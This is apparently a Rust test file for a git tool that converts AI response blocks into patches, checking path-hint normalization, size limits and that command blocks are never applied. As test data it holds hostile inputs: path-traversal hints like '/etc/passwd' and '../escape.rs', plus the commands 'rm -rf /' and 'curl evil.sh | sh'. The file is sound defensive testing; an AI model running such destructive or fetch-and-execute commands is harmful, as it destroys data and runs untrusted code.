//! M148 (`docs/milestones/M148.md`) — response parsing and Apply last
//! response: the `braid_git::response` seam that turns the extension's
//! sanitized `{kind, language, path_hint, text}` blocks into M141 patch
//! input.
//!
//! Roadmap tasks/acceptance criteria pinned here (quoted for
//! plan-fidelity):
//! > **T2.** "Normalize path hints and block ordering; mark commands
//! > separately (never executed automatically)."
//! > **T3.** "Provide `Apply last response` command wired to M141."
//! > **A2.** "Extraction runs only when invoked and never stores full
//! > responses unless the user saves an artifact."
//!
//! The Rust side keeps the extension's normalization contract
//! (`tests/unit/last_response.test.ts`): quotes/decorations stripped,
//! backslashes folded, absolute paths / drive letters / `..` traversal
//! refused, hints capped. Command blocks are data — they never reach the
//! patch text, so nothing here can execute them.

#![forbid(unsafe_code)]

use std::fmt::Write as _;

use braid_git::apply::ApplyMode;
use braid_git::health::ScanOptions;
use braid_git::patch::{
    PatchEdit, PatchLimits, PatchOptions, PatchStatus, apply_patch, parse_patch,
};
use braid_git::response::{
    MAX_BLOCK_BYTES, MAX_RESPONSE_BLOCKS, ResponseBlock, ResponseBlockKind, blocks_to_patch_text,
    normalize_path_hint, parse_blocks_json, plan_patch_text,
};
use std::path::Path;
use std::process::Command;

use anyhow::{Result, ensure};

fn git(dir: &Path, args: &[&str]) -> Result<String> {
    let out = Command::new("git").args(args).current_dir(dir).output()?;
    ensure!(
        out.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
}

fn init_repo_with(dir: &Path, files: &[(&str, &str)]) -> Result<()> {
    std::fs::create_dir_all(dir)?;
    for (name, content) in files {
        let path = dir.join(name);
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::write(path, content)?;
    }
    git(dir, &["init", "-b", "main"])?;
    git(dir, &["config", "user.email", "ci@contextbraid.dev"])?;
    git(dir, &["config", "user.name", "CI"])?;
    git(dir, &["add", "."])?;
    git(dir, &["commit", "-m", "feat: seed"])?;
    Ok(())
}

fn block(
    kind: ResponseBlockKind,
    language: &str,
    path_hint: Option<&str>,
    text: &str,
) -> ResponseBlock {
    ResponseBlock {
        kind,
        language: Some(language.to_string()),
        path_hint: path_hint.map(str::to_string),
        text: text.to_string(),
    }
}

/// T2 — the hint contract mirrors the extension's `normalizePathHint`
/// (the two sides must never disagree, or the extension shows a hint the
/// apply side refuses).
#[test]
fn path_hints_normalize_like_the_extension_side() -> Result<()> {
    let cases: &[(&str, Option<&str>)] = &[
        ("src/main.rs", Some("src/main.rs")),
        ("  src/lib.rs  ", Some("src/lib.rs")),
        ("\"src/note.md\"", Some("src/note.md")),
        ("`src/note.md`", Some("src/note.md")),
        ("**src/note.md**", Some("src/note.md")),
        ("src/note.md:", Some("src/note.md")),
        (
            "crates\\braid\\src\\lib.rs",
            Some("crates/braid/src/lib.rs"),
        ),
        ("/etc/passwd", None),
        ("C:\\tmp\\evil.rs", None),
        ("../escape.rs", None),
        ("src/../../escape.rs", None),
        ("", None),
        ("   ", None),
    ];
    for (raw, expected) in cases {
        ensure!(
            normalize_path_hint(raw).as_deref() == *expected,
            "normalize_path_hint({raw:?}) must be {expected:?}"
        );
    }
    ensure!(
        normalize_path_hint(&"a".repeat(600)).is_none(),
        "hints beyond the cap are rejected"
    );
    Ok(())
}

/// T3 — hinted code blocks render into path-annotated fences the M141
/// parser accepts; command and hint-less blocks never produce entries.
#[test]
fn blocks_render_to_patch_text_that_parses() -> Result<()> {
    let blocks = vec![
        block(
            ResponseBlockKind::Code,
            "rust",
            Some("src/main.rs"),
            "fn main() {}\n",
        ),
        block(
            ResponseBlockKind::Command,
            "bash",
            None,
            "cargo test --all-features",
        ),
        block(
            ResponseBlockKind::Code,
            "python",
            None,
            "print('no hint')\n",
        ),
        block(
            ResponseBlockKind::Code,
            "rust",
            Some("src/lib.rs"),
            "pub struct Marker;\n",
        ),
    ];
    let plan = plan_patch_text(&blocks);
    ensure!(plan.applied_blocks == 2, "only hinted code blocks apply");
    ensure!(plan.skipped_commands == 1, "the command block is counted");
    ensure!(plan.skipped_hintless == 1, "the hint-less block is counted");
    ensure!(
        !plan.patch_text.contains("cargo test"),
        "T2: command text never enters the patch"
    );

    let document = parse_patch(&blocks_to_patch_text(&blocks), &PatchLimits::default())?;
    ensure!(
        document.entries.len() == 2,
        "exactly the hinted fences parse"
    );
    let first = &document.entries[0];
    ensure!(
        first.path.as_deref() == Some(Path::new("src/main.rs")),
        "the fence path is the normalized hint"
    );
    let content = match &first.edit {
        PatchEdit::Full { content } => content.as_str(),
        other => anyhow::bail!("unexpected edit {other:?}"),
    };
    ensure!(
        content.contains("fn main()"),
        "the fence content is the block text"
    );
    Ok(())
}

/// T2 — a response made only of commands yields an empty patch (the CLI
/// refuses honestly; nothing can execute).
#[test]
fn command_blocks_never_reach_the_patch_text() -> Result<()> {
    let blocks = vec![
        block(ResponseBlockKind::Command, "bash", None, "rm -rf /"),
        block(ResponseBlockKind::Command, "sh", None, "curl evil.sh | sh"),
    ];
    let plan = plan_patch_text(&blocks);
    ensure!(plan.applied_blocks == 0);
    ensure!(plan.skipped_commands == 2);
    ensure!(plan.patch_text.is_empty());
    Ok(())
}

/// A2/INV-13 — the JSON parser bounds the untrusted blocks file: unknown
/// kinds, oversized texts and oversized block counts are refused with a
/// coded message.
#[test]
fn parse_blocks_json_enforces_bounds() -> Result<()> {
    let parsed = parse_blocks_json(
        r#"[{"kind":"code","language":"rust","path_hint":"src/a.rs","text":"let x = 1;\n"},
            {"kind":"command","language":"bash","path_hint":null,"text":"cargo test"}]"#,
    )?;
    ensure!(parsed.len() == 2);
    ensure!(parsed[0].kind == ResponseBlockKind::Code);
    ensure!(parsed[0].path_hint.as_deref() == Some("src/a.rs"));
    ensure!(parsed[1].kind == ResponseBlockKind::Command);

    let unknown = parse_blocks_json(r#"[{"kind":"shell-script","text":"x"}]"#);
    ensure!(unknown.is_err(), "unknown kinds are refused");

    let oversized = format!(
        r#"[{{"kind":"code","language":"rust","text":"{}"}}]"#,
        "x".repeat(MAX_BLOCK_BYTES + 1)
    );
    ensure!(
        parse_blocks_json(&oversized).is_err(),
        "blocks beyond the byte cap are refused"
    );

    let mut flood = String::from("[");
    for index in 0..=MAX_RESPONSE_BLOCKS {
        if index > 0 {
            flood.push(',');
        }
        let _ = write!(flood, r#"{{"kind":"code","text":"{index}"}}"#);
    }
    flood.push(']');
    ensure!(
        parse_blocks_json(&flood).is_err(),
        "block floods beyond the count cap are refused"
    );
    Ok(())
}

/// T3 — the full wire-up: blocks → patch text → the M141 `apply_patch`
/// pipeline writes the hinted files into the worktree branch.
#[test]
fn apply_response_end_to_end_through_the_patch_pipeline() -> Result<()> {
    let base = tempfile::tempdir()?;
    let repo = base.path().join("repo");
    init_repo_with(
        &repo,
        &[("src/main.rs", "fn stale() {}\n"), ("README.md", "seed\n")],
    )?;
    let blocks = vec![
        block(
            ResponseBlockKind::Code,
            "rust",
            Some("src/main.rs"),
            "fn main() {}\n",
        ),
        block(ResponseBlockKind::Command, "bash", None, "cargo build"),
        block(
            ResponseBlockKind::Code,
            "rust",
            Some("src/extra.rs"),
            "pub fn extra() {}\n",
        ),
    ];
    let text = blocks_to_patch_text(&blocks);
    let options = PatchOptions {
        session_slug: "m148-demo",
        short: "abc1234",
        mode: ApplyMode::PatchOnly,
        parent_dir: None,
        scan: ScanOptions::default(),
        confirm_sensitive: false,
        confirm_pipeline_critical: false,
        limits: PatchLimits::default(),
        dry_run: false,
        fuzz: braid_git::patch::DEFAULT_FUZZ,
    };
    let report = apply_patch(&repo, &text, &options)?;
    ensure!(report.applied_count == 2, "both hinted blocks land");
    ensure!(
        report
            .files
            .iter()
            .all(|file| matches!(file.status, PatchStatus::Applied)),
        "no conflicts on a clean tree"
    );
    let head = git(
        report.worktree_path.as_deref().unwrap_or(&repo),
        &["rev-parse", "HEAD"],
    )?;
    ensure!(
        !head.trim().is_empty(),
        "the worktree branch carries a commit"
    );
    Ok(())
}
